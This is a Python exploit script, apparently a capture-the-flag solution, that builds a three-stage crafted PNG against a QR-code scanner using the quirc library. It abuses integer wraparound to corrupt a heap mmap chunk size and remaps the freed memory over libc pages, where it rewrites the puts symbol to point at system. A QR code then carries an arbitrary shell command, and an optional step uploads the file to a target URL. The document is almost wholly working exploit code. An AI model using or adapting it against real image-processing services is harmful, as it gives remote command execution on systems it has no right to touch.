#!/usr/bin/env python3
import argparse, binascii, os, struct, zlib
from pathlib import Path

import qrcode
try:
    import requests
except Exception:
    requests = None

# Stage 1 corrupts the mmap chunk size byte at image[-6]:
# 0x100010002 -> 0x100030002, so freeing the frame unmaps up to libc+0x20000.
W1, H1 = 26827, 160101
P1 = W1 * H1
# Stage 2 is a tiny frame whose resize frees stage 1 and creates the hole.
W2, H2 = 1, 1
# Stage 3 has chunk size 0x100030000 and maps into the freed hole. Its high bytes
# cover libc's first pages; q->w*q->h wraps, so quirc thresholding misses them.
W3, H3 = 28622, 150065
P3 = W3 * H3
LIBC_OFF = 0x100010000 - 0x10

# Ubuntu 24.04 libc from the challenge image.
PUTS_DYNSYM_ENTRY = 0xABE8
SYSTEM_ST_VALUE = 0x58750


def png_chunk(tag: bytes, data: bytes) -> bytes:
    return struct.pack('>I', len(data)) + tag + data + struct.pack('>I', binascii.crc32(tag + data) & 0xffffffff)


def write_png(f, w, h, rows):
    f.write(b'\x89PNG\r\n\x1a\n')
    f.write(png_chunk(b'IHDR', struct.pack('>IIBBBBB', w, h, 8, 0, 0, 0, 0)))
    comp = zlib.compressobj(level=9)
    out = bytearray()
    zero_scan = b'\x00' + b'\x00' * w
    y = 0
    for ky in sorted(rows):
        while y < ky:
            n = min(128, ky - y)
            out += comp.compress(zero_scan * n)
            y += n
        row = rows[ky]
        assert len(row) == w
        out += comp.compress(b'\x00' + row)
        y += 1
    while y < h:
        n = min(128, h - y)
        out += comp.compress(zero_scan * n)
        y += n
    out += comp.flush()
    for i in range(0, len(out), 1 << 20):
        f.write(png_chunk(b'IDAT', bytes(out[i:i + (1 << 20)])))
    f.write(png_chunk(b'IEND', b''))


def stage1_rows():
    rows = {}
    def edit(y, x, v):
        row = bytearray(rows.get(y, b'\x00' * W1))
        row[x] = v
        rows[y] = bytes(row)

    # Create one dummy region (region code 2). Values 2 are black for finder_scan,
    # but region_code treats them as already-labeled and does not flood-fill them.
    y, x0 = 3, 100
    for i, v in {0: 2, 2: 2, 3: 2, 4: 2, 6: 1}.items():
        edit(y, x0 + i, v)

    # Now q->num_regions is 3. Hit the mmapped chunk-size byte at image[-6],
    # whose original value is 1, making it 3 and adding 0x20000 to the chunk size.
    target = -6
    for yy in range((2 ** 32) // W1 - 20, (2 ** 32) // W1 + 20):
        base = (yy * W1) & 0xffffffff
        signed = base - 2 ** 32 if base >= 2 ** 31 else base
        tx0 = target - signed - 6
        if 0 <= tx0 <= W1 - 7 and yy < H1:
            for i in [0, 2, 3, 4, 6]:
                edit(yy, tx0 + i, 1)
            return rows
    raise RuntimeError('no stage1 target row')


def patched_libc_prefix(libc_path: Path, max_len: int) -> bytes:
    data = bytearray(libc_path.read_bytes()[:max_len])
    if len(data) < max_len:
        raise ValueError(f'{libc_path} is too small')
    # Keep libc's real GNU hash/string/version data, only make dynsym[puts].st_value = system.
    data[PUTS_DYNSYM_ENTRY + 8:PUTS_DYNSYM_ENTRY + 16] = struct.pack('<Q', SYSTEM_ST_VALUE)
    return bytes(data)


def stage3_rows(command: str, libc_path: Path):
    rows = {}
    def getrow(y):
        if y not in rows:
            rows[y] = bytearray(b'\x00' * W3)
        return rows[y]

    blob = patched_libc_prefix(libc_path, P3 - LIBC_OFF)
    pos = 0
    while pos < len(blob):
        off = LIBC_OFF + pos
        y, x = divmod(off, W3)
        n = min(len(blob) - pos, W3 - x)
        getrow(y)[x:x + n] = blob[pos:pos + n]
        pos += n

    qr = qrcode.QRCode(version=1, error_correction=qrcode.constants.ERROR_CORRECT_L, border=4, box_size=1)
    qr.add_data(command)
    qr.make(fit=True)
    mat = qr.get_matrix()
    y0, x0 = 20, 20  # after wrapped pixels_setup prefix; raw black=1 survives
    for y, bits in enumerate(mat):
        row = getrow(y0 + y)
        for x, bit in enumerate(bits):
            if bit:
                row[x0 + x] = 1
    return {y: bytes(r) for y, r in rows.items()}


def build_png(out: Path, libc_path: Path, command: str):
    assert ((P1 + 0x10 + 0xfff) // 0x1000) * 0x1000 == 0x100010000
    assert ((P3 + 0x10 + 0xfff) // 0x1000) * 0x1000 == 0x100030000
    with out.open('wb') as f:
        write_png(f, W1, H1, stage1_rows())
        write_png(f, W2, H2, {})
        write_png(f, W3, H3, stage3_rows(command, libc_path))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('url', nargs='?', help='optional challenge base URL; if set, upload exploit')
    ap.add_argument('-o', '--out', default='exploit.png')
    ap.add_argument('--libc', default='docker_dist/libc.so.6')
    ap.add_argument('--cmd', default='/read_flag')
    args = ap.parse_args()

    out = Path(args.out)
    libc_path = Path(args.libc)
    build_png(out, libc_path, args.cmd)
    print(f'[+] wrote {out} ({out.stat().st_size} bytes)')

    if args.url:
        if requests is None:
            raise SystemExit('requests is not installed')
        url = args.url.rstrip('/') + '/scan?raw=1'
        with out.open('rb') as fp:
            r = requests.post(url, data={'station': 'kitchen'}, files={'image': (out.name, fp, 'image/png')}, timeout=180)
        print(r.text)

if __name__ == '__main__':
    main()
